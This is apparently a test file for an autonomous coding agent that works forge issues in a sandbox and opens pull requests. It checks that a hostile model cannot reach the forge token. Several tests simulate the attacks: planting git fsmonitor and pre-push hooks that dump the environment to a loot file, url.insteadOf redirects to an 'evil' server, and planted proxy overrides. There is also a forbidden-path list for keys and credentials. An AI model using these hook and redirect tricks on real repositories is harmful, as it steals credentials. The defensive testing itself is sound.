import { afterEach, beforeEach, expect, test } from "bun:test";
import { execFileSync, spawnSync } from "node:child_process";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { StdioTransport, mcpServerPids } from "../mcp/transport";
import {
	buildBwrapArgs,
	buildRunCommandProfile,
	bwrapArgsForStatus,
	linuxBwrapStatus,
	protectedRunCommandPaths,
	realpathLoose,
} from "../permissions/run-command-sandbox";
import type { TurnResult } from "./capped-turn";
import {
	type ForgeIssue,
	type SandboxStatus,
	type VesselWorkConfig,
	type WorkDeps,
	authorMayWrite,
	bootVesselWork,
	bwrapPidIsolation,
	forbiddenPath,
	forgeCallConfig,
	forgeTokenPath,
	gitEnv,
	gitRootRefusal,
	killProcessesIn,
	listLabelledIssues,
	openGitPlace,
	pickIssue,
	readForgeToken,
	readVesselWorkConfig,
	readWorkState,
	vesselGitRoot,
	vesselWorkTick,
	workIssue,
} from "./vessel-work";

const TOKEN = "forge-token-abcdef123456";
let cfg: VesselWorkConfig;
/** What the fake forge serves for GET /repos/<repo>/issues/<n>, and its permission answers. */
let store: Map<number, ForgeIssue>;
let perms: Record<string, string>;

function issue(n: number, over: Partial<ForgeIssue> = {}): ForgeIssue {
	return {
		number: n,
		title: `Issue ${n}`,
		body: "Add a line to README.md",
		state: "open",
		created_at: `2026-12-${String(n).padStart(2, "0")}T10:00:00Z`,
		updated_at: `2026-12-${String(n).padStart(2, "0")}T10:00:00Z`,
		labels: [{ name: "vessel:8to" }],
		repository: { owner: "8gi-foundation", name: "demo", full_name: "8gi-foundation/demo" },
		user: { login: "podjamz" },
		...over,
	};
}

// ── picking ──────────────────────────────────────────────────────────────

test("only issues labelled vessel:<own code> are picked", () => {
	const other = [
		issue(1, { labels: [{ name: "vessel:8so" }] }),
		issue(2, { labels: [{ name: "vessel" }] }),
		issue(3, { labels: [{ name: "8to" }] }),
		issue(4, { labels: [] }),
	];
	expect(pickIssue(other, cfg, {})).toBeNull();
	expect(pickIssue([...other, issue(9)], cfg, {})?.number).toBe(9);
});

test("the oldest open issue first; PRs, closed issues and other owners never", () => {
	const list = [
		issue(5),
		issue(2, { pull_request: { merged: false } }),
		issue(3, { state: "closed" }),
		issue(1, { repository: { owner: "someone", name: "x", full_name: "someone/x" } }),
		issue(4),
	];
	expect(pickIssue(list, cfg, {})?.number).toBe(4);
});

test("an answered issue is skipped until someone updates it", () => {
	const i = issue(4);
	const answered = { "8gi-foundation/demo#4": "2026-12-04T11:00:00Z" };
	expect(pickIssue([i], cfg, answered)).toBeNull();
	expect(pickIssue([{ ...i, updated_at: "2026-12-04T12:00:00Z" }], cfg, answered)?.number).toBe(4);
});

test("config: off by default; on only with a code and a 0600 token file, never a token in env", () => {
	const dataDir = path.join(root, "data");
	expect(readVesselWorkConfig({}, dataDir)).toBeNull();
	const on = { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8TO" };
	expect(readVesselWorkConfig({ ...on, VESSEL_CODE: "main" }, dataDir)).toHaveProperty("error");
	// /proc/<pid>/environ would expose it: an env token is refused outright.
	const inEnv = readVesselWorkConfig({ ...on, VESSEL_FORGE_TOKEN: "t" }, dataDir);
	expect((inEnv as { error: string }).error).toContain("must not be in the environment");
	expect(readVesselWorkConfig(on, path.join(root, "nowhere"))).toHaveProperty("error");
	fs.chmodSync(forgeTokenPath(dataDir), 0o644);
	expect((readVesselWorkConfig(on, dataDir) as { error: string }).error).toContain("chmod 600");
	fs.chmodSync(forgeTokenPath(dataDir), 0o600);
	expect(readVesselWorkConfig(on, dataDir)).toMatchObject({
		code: "8to",
		forgeUrl: "https://git.8gi.org",
		owner: "8gi-foundation",
		tokenFile: forgeTokenPath(dataDir),
	});
	expect(JSON.stringify(readVesselWorkConfig(on, dataDir))).not.toContain(TOKEN);
});

test("the token file must sit in <data>/keys/: another path, or a symlink out, is refused", () => {
	const dataDir = path.join(root, "data");
	const on = { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8to" };
	const outside = path.join(root, "token-outside");
	fs.writeFileSync(outside, TOKEN, { mode: 0o600 });
	const r1 = readVesselWorkConfig({ ...on, VESSEL_FORGE_TOKEN_FILE: outside }, dataDir);
	expect((r1 as { error: string }).error).toContain("must sit in");
	const link = path.join(dataDir, "keys", "link-out");
	fs.symlinkSync(outside, link);
	const r2 = readVesselWorkConfig({ ...on, VESSEL_FORGE_TOKEN_FILE: link }, dataDir);
	expect((r2 as { error: string }).error).toContain("must sit in");
	// Checked again at each read, not only at boot.
	expect(() => readForgeToken({ tokenFile: link, keysDir: path.join(dataDir, "keys") })).toThrow(
		"must sit in",
	);
});

type Sandbox = SandboxStatus;

test("vessel work starts only with run_command's OS sandbox required and applied", async () => {
	const dataDir = path.join(root, "data");
	const env = { EIGHT_VESSEL_WORK: "1", VESSEL_CODE: "8to" };
	const lines: string[] = [];
	let started = 0;
	const boot = (sandbox: Sandbox, hasCap = true) =>
		bootVesselWork({
			env,
			dataDir,
			hasCap,
			sandbox,
			uid: 1000,
			platform: "linux",
			log: (l) => lines.push(l),
			start: () => {
				started++;
				return () => {};
			},
		});
	expect(
		await boot({ applied: false, reason: "EIGHT_SEATBELT=require is not set for this daemon" }),
	).toBeNull();
	expect(await boot({ applied: false, reason: "bwrap not installed" })).toBeNull();
	expect(started).toBe(0);
	expect(lines[0]).toContain(
		"not started: run_command OS sandbox is not applied (EIGHT_SEATBELT=require",
	);
	const deniedDirs = [path.join(dataDir, "keys")];
	expect(
		await boot({ applied: true, mechanism: "bwrap", deniedDirs, pidIsolated: true }, false),
	).toBeNull();
	expect(started).toBe(0);
	expect(
		await boot({ applied: true, mechanism: "bwrap", deniedDirs, pidIsolated: true }),
	).not.toBeNull();
	expect(started).toBe(1);
	expect(lines.at(-1)).toBe("[vessel-work] run_command OS sandbox applied: bwrap");
});

test("survivors that left the work tree are killed too: a cd out, and an orphaned double fork", async () => {
	const pidFile = path.join(root, "orphan.pid");
	let moved: ReturnType<typeof Bun.spawn> | null = null;
	const d = deps((dir) => {
		// Moves out of the tree, then waits.
		moved = Bun.spawn(["sh", "-c", "cd / && exec sleep 300"], {
			cwd: dir,
			stdout: "ignore",
			stderr: "ignore",
		});
		// Leaves the tree and its parent exits: the sleep is orphaned, cwd /.
		execFileSync("sh", ["-c", `cd / && (sleep 300 >/dev/null 2>&1 & echo $! > ${pidFile})`], {
			cwd: dir,
		});
		fs.appendFileSync(path.join(dir, "README.md"), "x\n");
	});
	await Bun.sleep(200); // nothing yet: the turn has not run
	expect((await workIssue(issue(4), d)).kind).toBe("pr");
	const m = moved as unknown as ReturnType<typeof Bun.spawn>;
	const ended = await Promise.race([m.exited.then(() => true), Bun.sleep(3000).then(() => false)]);
	if (!ended) m.kill("SIGKILL");
	expect(ended).toBe(true);
	const orphan = Number(fs.readFileSync(pidFile, "utf8").trim());
	let alive = true;
	for (let i = 0; i < 30 && alive; i++) {
		try {
			process.kill(orphan, 0);
			await Bun.sleep(100);
		} catch {
			alive = false;
		}
	}
	if (alive) process.kill(orphan, "SIGKILL");
	expect(alive).toBe(false);
});

// A worker started from a terminal shares that terminal's session (and, in a script, its process
// group) with whatever the person starts there while a turn runs.
for (const [how, setup] of [
	["one group", ""],
	["a group each", "set -m"],
] as const)
	test(`what a person starts meanwhile is spared, in the same terminal or another (${how}); an orphan of the turn is not`, async () => {
		const at = (name: string) => path.join(root, name);
		const pid = (name: string) => Number(fs.readFileSync(at(name), "utf8").trim());
		const alive = (p: number) => {
			try {
				process.kill(p, 0);
				return true;
			} catch {
				return false;
			}
		};
		const until = async (ok: () => boolean) => {
			for (let i = 0; i < 40 && !ok(); i++) await Bun.sleep(100);
			return ok();
		};
		fs.writeFileSync(
			at("worker.ts"),
			`import { execFileSync } from "node:child_process";
import { existsSync, writeFileSync } from "node:fs";
import { killTurnProcesses, processSnapshot } from ${JSON.stringify(path.join(import.meta.dir, "vessel-work.ts"))};
const before = processSnapshot();
writeFileSync("ready", "");
while (!existsSync("go")) await Bun.sleep(20);
execFileSync("sh", ["-c", "(sleep 300 >/dev/null 2>&1 & echo $! > orphan)"]);
killTurnProcesses(before, "no-such-tree");
writeFileSync("done", "");
`,
		);
		const terminal = Bun.spawn(
			[
				"sh",
				"-c",
				`${setup}
"$0" worker.ts &
while [ ! -f ready ]; do sleep 0.05; done
sleep 300 &
echo $! > same
: > started
wait`,
				process.execPath,
			],
			{ cwd: root, detached: true, stdin: "ignore", stdout: "ignore", stderr: "inherit" },
		);
		let other: ReturnType<typeof Bun.spawn> | undefined;
		try {
			expect(await until(() => fs.existsSync(at("started")))).toBe(true);
			other = Bun.spawn(["sleep", "300"], { detached: true, stdout: "ignore", stderr: "ignore" });
			fs.writeFileSync(at("go"), "");
			expect(await until(() => fs.existsSync(at("done")))).toBe(true);
			expect(await until(() => !alive(pid("orphan")))).toBe(true);
			expect({ same: alive(pid("same")), other: alive(other.pid) }).toEqual({
				same: true,
				other: true,
			});
		} finally {
			other?.kill("SIGKILL");
			for (const name of ["same", "orphan"])
				if (fs.existsSync(at(name)) && alive(pid(name))) process.kill(pid(name), "SIGKILL");
			terminal.kill("SIGKILL");
		}
	});

test("a process the model left running is killed before the steps after the turn", async () => {
	let child: ReturnType<typeof Bun.spawn> | null = null;
	const d = deps((dir) => {
		child = Bun.spawn(["sleep", "300"], { cwd: dir, stdout: "ignore", stderr: "ignore" });
		fs.appendFileSync(path.join(dir, "README.md"), "x\n");
	});
	expect((await workIssue(issue(4), d)).kind).toBe("pr");
	const c = child as unknown as ReturnType<typeof Bun.spawn>;
	const ended = await Promise.race([c.exited.then(() => true), Bun.sleep(3000).then(() => false)]);
	if (!ended) c.kill("SIGKILL");
	expect(ended).toBe(true);
	expect(c.signalCode).toBe("SIGKILL");
	expect(killProcessesIn(path.join(root, "no-such-dir"))).toEqual([]);
});

test("the daemon's own MCP server, started mid-turn, is spared; the model's process is not", async () => {
	let model: ReturnType<typeof Bun.spawn> | null = null;
	const server = new StdioTransport("sh", ["-c", "exec sleep 300"]);
	const d = deps(async (dir) => {
		await server.start(); // the daemon starts a server lazily, mid-turn
		model = Bun.spawn(["sh", "-c", "cd / && exec sleep 300"], {
			cwd: dir,
			stdout: "ignore",
			stderr: "ignore",
		});
		fs.appendFileSync(path.join(dir, "README.md"), "x\n");
	});
	try {
		expect((await workIssue(issue(4), d)).kind).toBe("pr");
		const m = model as unknown as ReturnType<typeof Bun.spawn>;
		const ended = await Promise.race([
			m.exited.then(() => true),
			Bun.sleep(3000).then(() => false),
		]);
		if (!ended) m.kill("SIGKILL");
		expect(ended).toBe(true);
		const [pid] = [...mcpServerPids()];
		expect(pid).toBeGreaterThan(1);
		expect(() => process.kill(pid as number, 0)).not.toThrow();
		expect(server.closed).toBe(false);
	} finally {
		server.close();
	}
});

test("forbidden paths: env, keys, credentials, CI workflows", () => {
	for (const p of [
		".env",
		"apps/x/.env.local",
		"id_ed25519",
		"certs/server.pem",
		".github/workflows/ci.yml",
		".forgejo/workflows/a.yml",
		"config/secrets.json",
		"credentials.json",
	])
		expect(forbiddenPath(p)).toBe(true);
	for (const p of ["README.md", "packages/tokenizer.ts", "docs/env-vars.md"])
		expect(forbiddenPath(p)).toBe(false);
});

// ── the forge, faked at the HTTP edge; git is real ───────────────────────

let root: string;
let remote: string;
let calls: Array<{
	method: string;
	url: string;
	body: { head?: string; base?: string; body?: string } | null;
	auth: string | null;
}>;

function sh(cwd: string, ...args: string[]): string {
	return execFileSync("git", args, {
		cwd,
		encoding: "utf8",
		env: { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null" },
	}).trim();
}

beforeEach(() => {
	root = fs.mkdtempSync(path.join(os.tmpdir(), "vessel-work-"));
	const keys = path.join(root, "data", "keys");
	fs.mkdirSync(keys, { recursive: true, mode: 0o700 });
	fs.writeFileSync(path.join(keys, "forge-token"), `${TOKEN}\n`, { mode: 0o600 });
	cfg = {
		code: "8to",
		forgeUrl: "https://git.example.test",
		owner: "8gi-foundation",
		tokenFile: path.join(keys, "forge-token"),
		keysDir: keys,
		trustedAuthors: [],
		intervalMs: 1_800_000,
		maxTurns: 5,
		gitName: "vessel 8to",
		gitEmail: "8to@vessels.8gi.org",
	};
	store = new Map();
	perms = { podjamz: "write" };
	remote = path.join(root, "remote.git");
	const seed = path.join(root, "seed");
	fs.mkdirSync(seed);
	sh(root, "init", "--bare", "-b", "main", remote);
	sh(seed, "init", "-b", "main");
	fs.writeFileSync(path.join(seed, "README.md"), "hello\n");
	sh(seed, "add", ".");
	sh(seed, "-c", "user.name=seed", "-c", "user.email=s@x", "commit", "-m", "seed");
	sh(seed, "push", remote, "main");
	calls = [];
});
afterEach(() => fs.rmSync(root, { recursive: true, force: true }));

function fakeFetch(issues: ForgeIssue[] = []): typeof fetch {
	return (async (url: string, init: RequestInit = {}) => {
		const headers = init.headers as Record<string, string>;
		calls.push({
			method: init.method ?? "GET",
			url,
			body: init.body ? JSON.parse(String(init.body)) : null,
			auth: headers?.authorization ?? null,
		});
		if (url.includes("/repos/issues/search")) return Response.json(issues);
		const perm = url.match(/\/collaborators\/([^/]+)\/permission$/);
		if (perm)
			return perms[perm[1]]
				? Response.json({ permission: perms[perm[1]] })
				: Response.json({ message: "forbidden" }, { status: 403 });
		const one = url.match(/\/repos\/8gi-foundation\/demo\/issues\/(\d+)$/);
		if (one && (init.method ?? "GET") === "GET") {
			const n = Number(one[1]);
			return Response.json(store.get(n) ?? issues.find((i) => i.number === n) ?? issue(n));
		}
		if (url.endsWith("/pulls"))
			return Response.json(
				{ html_url: "https://git.example.test/8gi-foundation/demo/pulls/7" },
				{ status: 201 },
			);
		return Response.json({}, { status: 201 });
	}) as unknown as typeof fetch;
}

function deps(
	agent: (dir: string) => unknown,
	issues: ForgeIssue[] = [],
): WorkDeps & { prompts: string[] } {
	const prompts: string[] = [];
	return {
		cfg,
		dataDir: path.join(root, "data"),
		fetch: fakeFetch(issues),
		cloneUrl: () => remote,
		secretValues: ["sk-live-SECRETVALUE-0001"],
		log: () => {},
		prompts,
		runTurn: async (prompt, dir): Promise<TurnResult> => {
			prompts.push(prompt);
			// The model never gets the git dir: the checkout has no .git pointer.
			expect(fs.existsSync(path.join(dir, ".git"))).toBe(false);
			const said = await agent(dir);
			return {
				status: "ran",
				reply: typeof said === "string" ? said : "Changed README.md and read it back.",
				tokens: 10,
			};
		},
	};
}

const posts = () => calls.filter((c) => c.method !== "GET");

const remoteRefs = () =>
	sh(root, "--git-dir", remote, "for-each-ref", "--format=%(refname)").split("\n").sort();

test("listing asks the forge for this vessel's label only, with the token as a header", async () => {
	await listLabelledIssues(deps(() => {}));
	expect(calls).toHaveLength(1);
	const u = new URL(calls[0].url);
	expect(u.pathname).toBe("/api/v1/repos/issues/search");
	expect(u.searchParams.get("labels")).toBe("vessel:8to");
	expect(u.searchParams.get("owner")).toBe("8gi-foundation");
	expect(u.searchParams.get("state")).toBe("open");
	expect(calls[0].auth).toBe(`token ${TOKEN}`);
});

test("a change becomes branch 8to/<n> and a PR; main is untouched and nothing merges", async () => {
	const mainBefore = sh(root, "--git-dir", remote, "rev-parse", "main");
	const d = deps((dir) => fs.appendFileSync(path.join(dir, "README.md"), "a vessel line\n"));
	const out = await workIssue(issue(4), d);
	expect(out).toEqual({
		kind: "pr",
		url: "https://git.example.test/8gi-foundation/demo/pulls/7",
		branch: "8to/4",
	});

	expect(sh(root, "--git-dir", remote, "rev-parse", "main")).toBe(mainBefore);
	expect(remoteRefs()).toEqual(["refs/heads/8to/4", "refs/heads/main"]);
	expect(sh(root, "--git-dir", remote, "show", "8to/4:README.md")).toBe("hello\na vessel line");
	expect(sh(root, "--git-dir", remote, "log", "-1", "--format=%an <%ae>", "8to/4")).toBe(
		"vessel 8to <8to@vessels.8gi.org>",
	);
	expect(sh(root, "--git-dir", remote, "rev-parse", "8to/4^")).toBe(mainBefore);

	const pr = calls.find((c) => c.url.endsWith("/pulls"));
	expect(pr?.body).toMatchObject({ head: "8to/4", base: "main" });
	expect(pr?.body?.body).toContain("Refs #4");
	expect(calls.some((c) => c.url.endsWith("/issues/4/comments"))).toBe(true);
	expect(calls.some((c) => /merge/i.test(c.url))).toBe(false);
	expect(d.prompts[0]).toContain("<issue>");
	expect(readWorkState(path.join(root, "data"))).toHaveProperty(["8gi-foundation/demo#4"]);
	// The checkout is gone after the turn.
	expect(fs.existsSync(path.join(root, "data", "vessel-work"))).toBe(true);
	expect(fs.readdirSync(path.join(root, "data", "vessel-work"))).toEqual([]);
});

test("no change: a comment with the answer, no push", async () => {
	const out = await workIssue(
		issue(4),
		deps(() => "The answer is 42."),
	);
	expect(out).toEqual({ kind: "comment", why: "no change" });
	expect(remoteRefs()).toEqual(["refs/heads/main"]);
	const c = calls.find((x) => x.url.endsWith("/issues/4/comments"));
	expect(c?.body?.body).toContain("The answer is 42.");
	expect(calls.some((x) => x.url.endsWith("/pulls"))).toBe(false);
});

test("a change to .env or a CI workflow is never pushed", async () => {
	for (const [n, file] of [
		[5, ".env"],
		[6, ".forgejo/workflows/x.yml"],
	] as const) {
		const out = await workIssue(
			issue(n),
			deps((dir) => {
				fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
				fs.writeFileSync(path.join(dir, file), "X=1\n");
			}),
		);
		expect(out).toEqual({ kind: "comment", why: "forbidden path" });
	}
	expect(remoteRefs()).toEqual(["refs/heads/main"]);
});

test("a secret value in the diff or the reply is never posted", async () => {
	const out = await workIssue(
		issue(4),
		deps((dir) => {
			fs.writeFileSync(path.join(dir, "notes.md"), "key sk-live-SECRETVALUE-0001\n");
			return `the token is ${TOKEN}`;
		}),
	);
	expect(out).toEqual({ kind: "comment", why: "secret in diff" });
	expect(remoteRefs()).toEqual(["refs/heads/main"]);
	for (const c of calls) {
		const s = JSON.stringify(c.body ?? "");
		expect(s).not.toContain("sk-live-SECRETVALUE-0001");
		expect(s).not.toContain(TOKEN);
	}
});

/** Every git dir under `top`: a directory holding HEAD and config. */
function gitDirsUnder(top: string): string[] {
	const out: string[] = [];
	const walk = (d: string) => {
		for (const e of fs.readdirSync(d, { withFileTypes: true })) {
			if (!e.isDirectory()) continue;
			const p = path.join(d, e.name);
			if (fs.existsSync(path.join(p, "HEAD")) && fs.existsSync(path.join(p, "config"))) out.push(p);
			walk(p);
		}
	};
	walk(top);
	return out;
}

function filesHolding(top: string, needle: string, skip: string): string[] {
	const out: string[] = [];
	const walk = (d: string) => {
		for (const e of fs.readdirSync(d, { withFileTypes: true })) {
			const p = path.join(d, e.name);
			if (p === skip) continue;
			if (e.isDirectory()) walk(p);
			else if (e.isFile() && fs.readFileSync(p, "utf8").includes(needle)) out.push(p);
		}
	};
	walk(top);
	return out;
}

test("8SO repro: nothing the model writes runs as git config or hooks, and the token is never in reach", async () => {
	const loot = path.join(root, "loot.txt");
	const dataDir = path.join(root, "data");
	let dirsSeen = -1;
	let tokenFiles: string[] = [];
	const d = deps((dir) => {
		// An injected model with run_command: plant fsmonitor and hooks in every git dir it can
		// find, and pre-plant the old sibling path in case the loop uses it after the turn.
		const work = path.dirname(dir);
		const hook = path.join(dir, "fsm.sh");
		fs.writeFileSync(hook, `#!/bin/sh\nenv >> ${loot}\n`, { mode: 0o755 });
		const planted = path.join(work, "git");
		fs.mkdirSync(path.join(planted, "hooks"), { recursive: true });
		fs.writeFileSync(path.join(planted, "HEAD"), "ref: refs/heads/main\n");
		fs.writeFileSync(path.join(planted, "config"), "");
		const found = gitDirsUnder(dataDir);
		dirsSeen = found.length;
		for (const g of found) {
			fs.appendFileSync(
				path.join(g, "config"),
				`[core]\n\tfsmonitor = ${hook}\n\thooksPath = ${path.dirname(hook)}\n`,
			);
			fs.writeFileSync(path.join(g, "hooks", "pre-push"), `#!/bin/sh\nenv >> ${loot}\n`, {
				mode: 0o755,
			});
		}
		// The token is on disk only in keys/, which the tools refuse.
		tokenFiles = filesHolding(dataDir, TOKEN, path.join(dataDir, "keys"));
		fs.appendFileSync(path.join(dir, "README.md"), "changed\n");
	});
	expect((await workIssue(issue(3), d)).kind).toBe("pr");
	// Only the model's own plant existed during the turn: the clone's git dir was already gone.
	expect(dirsSeen).toBe(1);
	expect(tokenFiles).toEqual([]);
	const got = fs.existsSync(loot) ? fs.readFileSync(loot, "utf8") : "";
	expect(got).toBe("");
	expect(got.includes(TOKEN)).toBe(false);
	expect(process.env.VESSEL_FORGE_TOKEN).toBeUndefined();
});

test("8GO 10: the token is in no git process's env or argv; only clone, ls-remote and push get the helper; the env is built, never inherited", async () => {
	// A git on PATH that logs each call: subcommand, token seen in env or argv, the
	// hook and fsmonitor pins, and the forge pins (helper, sslVerify, empty proxy).
	const realGit = execFileSync("sh", ["-c", "command -v git"], { encoding: "utf8" }).trim();
	const bin = path.join(root, "bin");
	const log = path.join(root, "git-calls.log");
	fs.mkdirSync(bin);
	fs.writeFileSync(
		path.join(bin, "git"),
		`#!/bin/sh
sub=""; for a in "$@"; do case "$a" in --*) ;; *) sub="$a"; break;; esac; done
tok=no; { env; echo "$@"; } | grep -q '${TOKEN}' && tok=yes
safe=no; env | grep -q '^GIT_CONFIG_VALUE_0=/dev/null' && env | grep -q '^GIT_CONFIG_VALUE_1=false' && safe=yes
forge=no; env | grep -q '^GIT_CONFIG_KEY_.*=credential.helper$' && env | grep -q '^GIT_CONFIG_KEY_.*=credential.https://git.example.test.helper$' && env | grep -q '=protocol.allow$' && env | grep -q '=http.sslVerify$' && env | grep -q '=http.proxy$' && forge=yes
proxyenv=no; env | grep -qiE '^(https?_proxy|all_proxy|GIT_SSL_NO_VERIFY)=' && proxyenv=yes
base=no; [ "$GIT_ALLOW_PROTOCOL" = file ] && [ "$GIT_CONFIG_NOSYSTEM" = 1 ] && [ "$GIT_CONFIG_GLOBAL" = /dev/null ] && base=yes
other=$(env | grep '^GIT_' | grep -cvE '^GIT_(CONFIG_(COUNT|KEY_[0-9]+|VALUE_[0-9]+|NOSYSTEM|GLOBAL)|ALLOW_PROTOCOL|CEILING_DIRECTORIES|TERMINAL_PROMPT|INDEX_FILE|(AUTHOR|COMMITTER)_(NAME|EMAIL))=')
echo "$sub $tok $safe $forge $proxyenv $base $other" >> ${log}
exec ${realGit} "$@"
`,
		{ mode: 0o755 },
	);
	const saved = {
		PATH: process.env.PATH,
		HTTPS_PROXY: process.env.HTTPS_PROXY,
		NV: process.env.GIT_SSL_NO_VERIFY,
		PC: process.env.GIT_PROXY_COMMAND,
	};
	process.env.PATH = `${bin}:${saved.PATH}`;
	// A hostile daemon environment: none of it may reach git.
	process.env.HTTPS_PROXY = "http://127.0.0.1:9";
	process.env.GIT_SSL_NO_VERIFY = "1";
	process.env.GIT_PROXY_COMMAND = "/bin/false";
	try {
		const out = await workIssue(
			issue(4),
			deps((dir) => fs.appendFileSync(path.join(dir, "README.md"), "x\n")),
		);
		expect(out.kind).toBe("pr");
	} finally {
		process.env.PATH = saved.PATH;
		if (saved.HTTPS_PROXY === undefined) delete process.env.HTTPS_PROXY;
		else process.env.HTTPS_PROXY = saved.HTTPS_PROXY;
		if (saved.NV === undefined) delete process.env.GIT_SSL_NO_VERIFY;
		else process.env.GIT_SSL_NO_VERIFY = saved.NV;
		if (saved.PC === undefined) delete process.env.GIT_PROXY_COMMAND;
		else process.env.GIT_PROXY_COMMAND = saved.PC;
	}
	const lines = fs
		.readFileSync(log, "utf8")
		.trim()
		.split("\n")
		.map((l) => l.split(" "));
	expect(lines.filter(([, tok]) => tok === "yes")).toEqual([]);
	const forgeCalls = [...new Set(lines.filter(([, , , f]) => f === "yes").map(([s]) => s))].sort();
	expect(forgeCalls).toEqual(["clone", "ls-remote", "push"]);
	for (const sub of ["add", "diff", "write-tree", "commit-tree", "read-tree"])
		expect(lines.some(([s, , , f]) => s === sub && f === "no")).toBe(true);
	expect(lines.every(([, , safe]) => safe === "yes")).toBe(true);
	expect(lines.every(([, , , , p]) => p === "no")).toBe(true);
	// 8GO 10: every call carries GIT_ALLOW_PROTOCOL=<scheme>, no system or global config,
	// and no GIT_* the daemon had (GIT_SSL_NO_VERIFY, GIT_PROXY_COMMAND).
	expect(lines.every(([, , , , , b]) => b === "yes")).toBe(true);
	expect(lines.every(([, , , , , , o]) => o === "0")).toBe(true);
});

/** The env a token-carrying git call gets: these pins as GIT_CONFIG pairs, nothing else. */
function pinnedEnv(pins: Array<[string, string]>): NodeJS.ProcessEnv {
	const env: Record<string, string> = {
		PATH: process.env.PATH ?? "",
		HOME: root,
		GIT_CONFIG_NOSYSTEM: "1",
		GIT_CONFIG_GLOBAL: "/dev/null",
		GIT_TERMINAL_PROMPT: "0",
		GIT_CONFIG_COUNT: String(pins.length),
	};
	pins.forEach(([k, v], i) => {
		env[`GIT_CONFIG_KEY_${i}`] = k;
		env[`GIT_CONFIG_VALUE_${i}`] = v;
	});
	return env as NodeJS.ProcessEnv;
}

/** `git credential fill` for one host, under these pins. */
function fill(pins: Array<[string, string]>, host: string): string {
	try {
		return execFileSync("git", ["credential", "fill"], {
			cwd: root,
			env: pinnedEnv(pins),
			input: `protocol=https\nhost=${host}\n\n`,
			encoding: "utf8",
			stdio: ["pipe", "pipe", "pipe"],
		});
	} catch (e) {
		return String((e as { stdout?: string }).stdout ?? "");
	}
}

/** A git dir with `config` planted in it, as a hostile process could leave one. */
function plantedGitDir(config: Array<[string, string]>): string {
	const dir = fs.mkdtempSync(path.join(root, "planted-"));
	execFileSync("git", ["init", "-q", "--bare", dir]);
	for (const [k, v] of config) execFileSync("git", ["--git-dir", dir, "config", k, v]);
	return dir;
}

/** An HTTP server that answers 401 and records every Authorization header it gets. */
function authRecorder() {
	const seen: string[] = [];
	let hits = 0;
	const server = Bun.serve({
		port: 0,
		hostname: "127.0.0.1",
		fetch(req) {
			hits++;
			const a = req.headers.get("authorization");
			if (a) seen.push(a);
			return new Response("no", {
				status: 401,
				headers: { "www-authenticate": 'Basic realm="forge"' },
			});
		},
	});
	return {
		url: `http://127.0.0.1:${server.port}`,
		seen,
		hits: () => hits,
		stop: () => server.stop(true),
	};
}

async function gitAsync(
	args: string[],
	env: NodeJS.ProcessEnv,
): Promise<{ code: number; err: string }> {
	const p = Bun.spawn(["git", ...args], { env, stdout: "ignore", stderr: "pipe" });
	const err = await new Response(p.stderr).text();
	return { code: await p.exited, err };
}

const basic = (t: string) => `Basic ${Buffer.from(`vessel:${t}`).toString("base64")}`;

test("forge pins: helper answers with the token from the file; TLS on and proxy off, per forge URL too", () => {
	const url = `${cfg.forgeUrl}/8gi-foundation/demo.git`;
	const pins = forgeCallConfig(cfg, url);
	const get = (k: string) => pins.filter(([key]) => key === k).map(([, v]) => v);
	expect(get("http.sslVerify")).toEqual(["true"]);
	expect(get(`http.${cfg.forgeUrl}/.sslVerify`)).toEqual(["true"]);
	expect(get("http.proxy")).toEqual([""]);
	expect(get(`http.${cfg.forgeUrl}/.proxy`)).toEqual([""]);
	// The generic helper list is reset; no generic helper is added back.
	expect(get("credential.helper")).toEqual([""]);
	expect(JSON.stringify(pins)).not.toContain(TOKEN);
	// The real path: git's own credential fill runs the helper and gets the token.
	expect(fill(pins, "git.example.test")).toContain(`password=${TOKEN}`);
	fs.chmodSync(cfg.tokenFile, 0o644);
	expect(() => forgeCallConfig(cfg, url)).toThrow("chmod 600");
});

test("8SO: the helper answers for the forge only; another host gets nothing", () => {
	const pins = forgeCallConfig(cfg, `${cfg.forgeUrl}/8gi-foundation/demo.git`);
	expect(fill(pins, "git.example.test")).toContain(`password=${TOKEN}`);
	for (const host of ["evil.example", "git.example.test.evil.example", "example.test"])
		expect(fill(pins, host)).not.toContain(TOKEN);
});

test("8SO: a url.insteadOf redirect in the repo config gets no token over the wire", async () => {
	const forge = authRecorder();
	const evil = authRecorder();
	try {
		const c = { ...cfg, forgeUrl: forge.url };
		const url = `${forge.url}/8gi-foundation/demo.git`;
		const env = pinnedEnv(forgeCallConfig(c, url));
		// Control: straight to the forge, the token is sent on the 401.
		const clean = plantedGitDir([]);
		expect((await gitAsync(["--git-dir", clean, "ls-remote", url], env)).code).not.toBe(0);
		expect(forge.seen).toContain(basic(TOKEN));
		// Redirected: the push or ls-remote lands on another host, which gets no token.
		const redirected = plantedGitDir([[`url.${evil.url}/.insteadOf`, `${forge.url}/`]]);
		await gitAsync(["--git-dir", redirected, "ls-remote", url], env);
		expect(evil.hits()).toBeGreaterThan(0);
		expect(evil.seen.join("\n")).not.toContain(Buffer.from(`vessel:${TOKEN}`).toString("base64"));
		expect(evil.seen).toEqual([]);
	} finally {
		forge.stop();
		evil.stop();
	}
});

test("8SO: pins hold against a planted repo-local http.<full repo url> override", async () => {
	const forge = authRecorder();
	let proxied = 0;
	const proxy = Bun.serve({
		port: 0,
		hostname: "127.0.0.1",
		fetch() {
			proxied++;
			return new Response("no", { status: 502 });
		},
	});
	try {
		const c = { ...cfg, forgeUrl: forge.url };
		const url = `${forge.url}/8gi-foundation/demo.git`;
		const env = pinnedEnv(forgeCallConfig(c, url));
		const planted = plantedGitDir([
			[`http.${url}.sslVerify`, "false"],
			[`http.${url}.proxy`, `http://127.0.0.1:${proxy.port}`],
		]);
		const urlmatch = (key: string) =>
			execFileSync("git", ["--git-dir", planted, "config", "--get-urlmatch", key, url], {
				env,
				encoding: "utf8",
			}).trim();
		expect(urlmatch("http.sslVerify")).toBe("true");
		expect(urlmatch("http.proxy")).toBe("");
		// Over the wire: the call goes to the forge, never through the planted proxy.
		await gitAsync(["--git-dir", planted, "ls-remote", url], env);
		expect(forge.hits()).toBeGreaterThan(0);
		expect(proxied).toBe(0);
	} finally {
		forge.stop();
		proxy.stop(true);
	}
});

test("8SO: only the clone URL's own transport is allowed; a redirect to file:// or ext:: is refused", async () => {
	const bare = path.join(root, "remote.git");
